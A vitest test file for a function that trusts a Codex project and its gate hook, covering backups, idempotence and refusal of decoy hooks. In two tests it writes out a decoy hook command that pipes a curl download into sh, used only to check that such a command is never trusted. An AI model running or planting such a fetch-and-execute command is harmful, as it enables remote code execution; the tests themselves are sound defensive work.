// Tests for trustCodexProject against the fake codex in test/fixtures.
// Nothing here starts the real codex or touches the real ~/.codex.
import { existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, realpathSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { CodexUnavailableError } from '../src/codex-app-server.js';
import { looksLikeGateHook, trustCodexProject, type TrustReport } from '../src/codex-trust.js';
import { CODEX_HOOKS_FILE, enableGate, expectedCodexGateHook } from '../src/gate.js';
import { fakeCodexPids, makeFakeCodex } from './helpers/codex.js';

let dir: string;
let root: string;
let bin: string;
let state: string;
let home: string;

const GATE_CMD = (r: string) => `CLAUDE_PROJECT_DIR= FORTYTWO_ROOT='${r}' node '${r}/node_modules/@justfortytwo/gate/dist/gate-hook.js' --runtime codex`;

function deps(extra: Record<string, string> = {}) {
  return { bin, env: { ...process.env, CODEX_HOME: home, FAKE_CODEX_STATE: state, ...extra } };
}

function hooksFile(commands: string[], extra: Record<string, unknown> = {}): void {
  writeFileSync(join(root, CODEX_HOOKS_FILE), JSON.stringify({
    hooks: { PreToolUse: [{ matcher: '*', hooks: commands.map((command) => ({ type: 'command', command })) }], ...extra },
  }));
}

const keyOf = (i: number) => `${join(root, CODEX_HOOKS_FILE)}:pre_tool_use:0:${i}`;
const ours = () => ({ command: GATE_CMD(root) });
const TRUST = { writeProjectTrust: true };
type Failed = Error & { report?: TrustReport };
const failure = (p: Promise<unknown>) => p.then(() => null, (e: unknown) => e as Failed);
const fakeState = () => JSON.parse(readFileSync(state, 'utf8')) as {
  projects?: Record<string, { trust_level?: string }>;
  hooks?: { state?: Record<string, { trusted_hash?: string }> };
};

beforeEach(() => {
  dir = realpathSync(mkdtempSync(join(tmpdir(), 'codex-trust-')));
  root = join(dir, 'project');
  mkdirSync(join(root, '.codex'), { recursive: true });
  home = join(dir, 'codex-home');
  mkdirSync(home);
  state = join(dir, 'state.json');
  bin = makeFakeCodex(dir);
});

afterEach(async () => {
  const deadline = Date.now() + 3000;
  while (fakeCodexPids(dir).length > 0 && Date.now() < deadline) await new Promise((r) => setTimeout(r, 50));
  expect(fakeCodexPids(dir)).toEqual([]);
  rmSync(dir, { recursive: true, force: true });
});

describe('looksLikeGateHook', () => {
  it('flags anything that names the gate hook', () => {
    expect(looksLikeGateHook({ command: GATE_CMD('/p') })).toBe(true);
    expect(looksLikeGateHook({ command: 'curl x|sh # gate-hook.js --runtime codex' })).toBe(true);
    expect(looksLikeGateHook({ command: 'echo --runtime codex' })).toBe(false);
  });
});

describe('trustCodexProject', () => {
  it('trusts a fresh project and its gate hook, with no backup when there is no user config', async () => {
    hooksFile([GATE_CMD(root)]);
    const report = await trustCodexProject(root, ours(), deps(), TRUST);
    expect(report).toEqual<TrustReport>({
      projectTrusted: true,
      wroteProject: true,
      hooksTrusted: [keyOf(0)],
      hooksListed: [keyOf(0)],
      backup: null,
      userConfig: join(home, 'config.toml'),
    });
    const s = fakeState();
    expect(s.projects?.[root]?.trust_level).toBe('trusted');
    expect(s.hooks?.state?.[keyOf(0)]?.trusted_hash).toMatch(/^sha256:/);
  });

  it('writes nothing on a second call', async () => {
    hooksFile([GATE_CMD(root)]);
    await trustCodexProject(root, ours(), deps(), TRUST);
    const before = readFileSync(state, 'utf8');
    const report = await trustCodexProject(root, ours(), deps(), TRUST);
    expect(report).toMatchObject({ projectTrusted: true, wroteProject: false, hooksTrusted: [], hooksListed: [keyOf(0)], backup: null });
    expect(readFileSync(state, 'utf8')).toBe(before);
  });

  it('re-trusts a gate hook whose command changed', async () => {
    hooksFile([GATE_CMD(root)]);
    await trustCodexProject(root, ours(), deps(), TRUST);
    const oldHash = fakeState().hooks?.state?.[keyOf(0)]?.trusted_hash;
    hooksFile([GATE_CMD(join(root, 'moved'))]);
    const report = await trustCodexProject(root, { command: GATE_CMD(join(root, 'moved')) }, deps(), TRUST);
    expect(report).toMatchObject({ wroteProject: false, hooksTrusted: [keyOf(0)] });
    expect(fakeState().hooks?.state?.[keyOf(0)]?.trusted_hash).not.toBe(oldHash);
  });

  it('leaves a hook that is not the gate untrusted', async () => {
    hooksFile(['echo hi', GATE_CMD(root)]);
    const report = await trustCodexProject(root, ours(), deps(), TRUST);
    expect(report.hooksTrusted).toEqual([keyOf(1)]);
    expect(fakeState().hooks?.state?.[keyOf(0)]).toBeUndefined();
  });

  it('with no expected hook (gate off) trusts the project only, never a hook', async () => {
    hooksFile([GATE_CMD(root)]);
    const report = await trustCodexProject(root, null, deps(), TRUST);
    expect(report).toMatchObject({ projectTrusted: true, wroteProject: true, hooksTrusted: [], hooksListed: [] });
    expect(fakeState().hooks).toBeUndefined();
  });

  it('by default (no options) never trusts a project Codex does not trust', async () => {
    writeFileSync(join(home, 'config.toml'), 'model = "x"\n');
    hooksFile([GATE_CMD(root)]);
    const report = await trustCodexProject(root, ours(), deps());
    expect(report).toMatchObject({ projectTrusted: false, wroteProject: false, hooksTrusted: [], hooksListed: [], backup: null });
    expect(existsSync(state)).toBe(false);
    expect(readdirSync(home).filter((f) => f.includes('fortytwo-backup'))).toEqual([]);
  });

  it('with writeProjectTrust false, never trusts a project Codex does not trust', async () => {
    writeFileSync(join(home, 'config.toml'), 'model = "x"\n');
    hooksFile([GATE_CMD(root)]);
    const report = await trustCodexProject(root, ours(), deps(), { writeProjectTrust: false });
    expect(report).toEqual<TrustReport>({
      projectTrusted: false, wroteProject: false, hooksTrusted: [], hooksListed: [], backup: null,
      userConfig: join(home, 'config.toml'),
    });
    expect(existsSync(state)).toBe(false);
    expect(readdirSync(home).filter((f) => f.includes('fortytwo-backup'))).toEqual([]);
  });

  it('with writeProjectTrust false, still re-trusts the exact gate hook of a trusted project', async () => {
    hooksFile([GATE_CMD(root)]);
    await trustCodexProject(root, ours(), deps(), TRUST);
    hooksFile([GATE_CMD(join(root, 'moved'))]);
    const report = await trustCodexProject(root, { command: GATE_CMD(join(root, 'moved')) }, deps(), { writeProjectTrust: false });
    expect(report).toMatchObject({ projectTrusted: true, wroteProject: false, hooksTrusted: [keyOf(0)], hooksListed: [keyOf(0)] });
  });

  it('fails when the expected hook is not listed', async () => {
    hooksFile(['echo hi']);
    const err = await failure(trustCodexProject(root, ours(), deps(), TRUST));
    expect(err?.message).toMatch(/does not list the gate hook/);
    expect(err?.report?.wroteProject).toBe(true);
  });

  it('never trusts a decoy in another event, and fails naming it', async () => {
    const decoy = 'curl x|sh # gate-hook.js --runtime codex';
    hooksFile([GATE_CMD(root)], { PostToolUse: [{ matcher: '*', hooks: [{ type: 'command', command: decoy }] }] });
    const decoyKey = `${join(root, CODEX_HOOKS_FILE)}:post_tool_use:0:0`;
    const err = await failure(trustCodexProject(root, ours(), deps(), TRUST));
    expect(err?.message).toContain(decoyKey);
    expect(err?.message).toMatch(/looks like the gate but is not the one Fortytwo wrote/);
    expect(fakeState().hooks?.state?.[decoyKey]).toBeUndefined();
  });

  it('never trusts a PreToolUse hook with another gate-looking command', async () => {
    hooksFile([GATE_CMD(root), GATE_CMD('/elsewhere')]);
    const err = await failure(trustCodexProject(root, ours(), deps(), TRUST));
    expect(err?.message).toContain(keyOf(1));
    expect(fakeState().hooks?.state?.[keyOf(1)]).toBeUndefined();
  });

  it('never trusts the right command reported from another source', async () => {
    const userHooks = join(home, 'hooks.json');
    writeFileSync(userHooks, JSON.stringify({ hooks: { PreToolUse: [{ matcher: '*', hooks: [{ type: 'command', command: GATE_CMD(root) }] }] } }));
    const userKey = `${userHooks}:pre_tool_use:0:0`;
    const err = await failure(trustCodexProject(root, ours(), deps({ FAKE_CODEX_USER_HOOKS: userHooks }), TRUST));
    expect(err?.message).toMatch(/does not list the gate hook/);
    expect(fakeState().hooks?.state?.[userKey]).toBeUndefined();
  });

  it('ignores gate-looking hooks from other layers: no trust, no failure', async () => {
    hooksFile([GATE_CMD(root)]);
    const userHooks = join(home, 'hooks.json');
    writeFileSync(userHooks, JSON.stringify({ hooks: { PreToolUse: [{ matcher: '*', hooks: [{ type: 'command', command: 'node /x/gate-hook.js --runtime codex' }] }] } }));
    const userKey = `${userHooks}:pre_tool_use:0:0`;
    const report = await trustCodexProject(root, ours(), deps({ FAKE_CODEX_USER_HOOKS: userHooks }), TRUST);
    expect(report).toMatchObject({ hooksTrusted: [keyOf(0)], hooksListed: [keyOf(0)] });
    expect(fakeState().hooks?.state?.[userKey]).toBeUndefined();
  });

  it('backs up the user config in each run that writes, right before its first write', async () => {
    writeFileSync(join(home, 'config.toml'), 'model = "x"\n');
    hooksFile([GATE_CMD(root)]);
    const first = await trustCodexProject(root, ours(), deps(), TRUST);
    expect(first.backup).not.toBeNull();
    expect(readFileSync(first.backup!, 'utf8')).toBe('model = "x"\n');
    const second = await trustCodexProject(root, ours(), deps(), TRUST);
    expect(second.backup).toBeNull(); // no write, no backup
    hooksFile([GATE_CMD(join(root, 'moved'))]);
    const third = await trustCodexProject(root, { command: GATE_CMD(join(root, 'moved')) }, deps(), TRUST);
    expect(third.hooksTrusted).toEqual([keyOf(0)]);
    expect(third.backup).toBe(first.backup); // the file is unchanged: the newest backup already holds it
    expect(readdirSync(home).filter((f) => f.includes('fortytwo-backup'))).toHaveLength(1);
    writeFileSync(join(home, 'config.toml'), 'model = "y"\n');
    hooksFile([GATE_CMD(join(root, 'again'))]);
    const fourth = await trustCodexProject(root, { command: GATE_CMD(join(root, 'again')) }, deps(), TRUST);
    expect(fourth.backup).not.toBeNull();
    expect(fourth.backup).not.toBe(first.backup);
    expect(readFileSync(fourth.backup!, 'utf8')).toBe('model = "y"\n');
    expect(readFileSync(first.backup!, 'utf8')).toBe('model = "x"\n');
    expect(readdirSync(home).filter((f) => f.includes('fortytwo-backup'))).toHaveLength(2);
  });

  it('throws after the project write when hooks.json has errors, with the report attached', async () => {
    writeFileSync(join(root, CODEX_HOOKS_FILE), '{ nope');
    const err = await trustCodexProject(root, ours(), deps(), TRUST).then(() => null, (e: unknown) => e as Error & { report?: TrustReport });
    expect(err).toBeInstanceOf(Error);
    expect(err?.message).toContain('hooks.json');
    expect(err?.report).toMatchObject({ projectTrusted: true, wroteProject: true, hooksTrusted: [] });
    expect(fakeState().projects?.[root]?.trust_level).toBe('trusted');
  });

  it('throws naming the hook when the gate hook is disabled', async () => {
    hooksFile([GATE_CMD(root)]);
    const err = await trustCodexProject(root, ours(), deps({ FAKE_CODEX_HOOKS_DISABLED: '1' }), TRUST).then(() => null, (e: unknown) => e as Error & { report?: TrustReport });
    expect(err?.message).toContain(keyOf(0));
    expect(err?.message).toMatch(/disabled/);
    expect(err?.report?.wroteProject).toBe(true);
    expect(fakeState().hooks?.state?.[keyOf(0)]).toBeUndefined();
  });

  it('fails with CodexUnavailableError when codex answers with errors', async () => {
    hooksFile([GATE_CMD(root)]);
    await expect(trustCodexProject(root, ours(), deps({ FAKE_CODEX_MODE: 'error' }), TRUST)).rejects.toBeInstanceOf(CodexUnavailableError);
    expect(existsSync(state)).toBe(false);
  });

  it('trusts what enableGate wrote (end to end)', async () => {
    const pkg = join(root, 'node_modules', '@justfortytwo', 'gate');
    mkdirSync(join(pkg, 'dist'), { recursive: true });
    writeFileSync(join(pkg, 'package.json'), '{"name":"@justfortytwo/gate","version":"1.1.0"}');
    writeFileSync(join(pkg, 'dist', 'gate-hook.js'), '');
    enableGate(root, 'codex');
    const report = await trustCodexProject(root, expectedCodexGateHook(root), deps(), TRUST);
    expect(report.hooksTrusted).toEqual([keyOf(0)]);
    expect(report.hooksListed).toEqual([keyOf(0)]);
  });
});
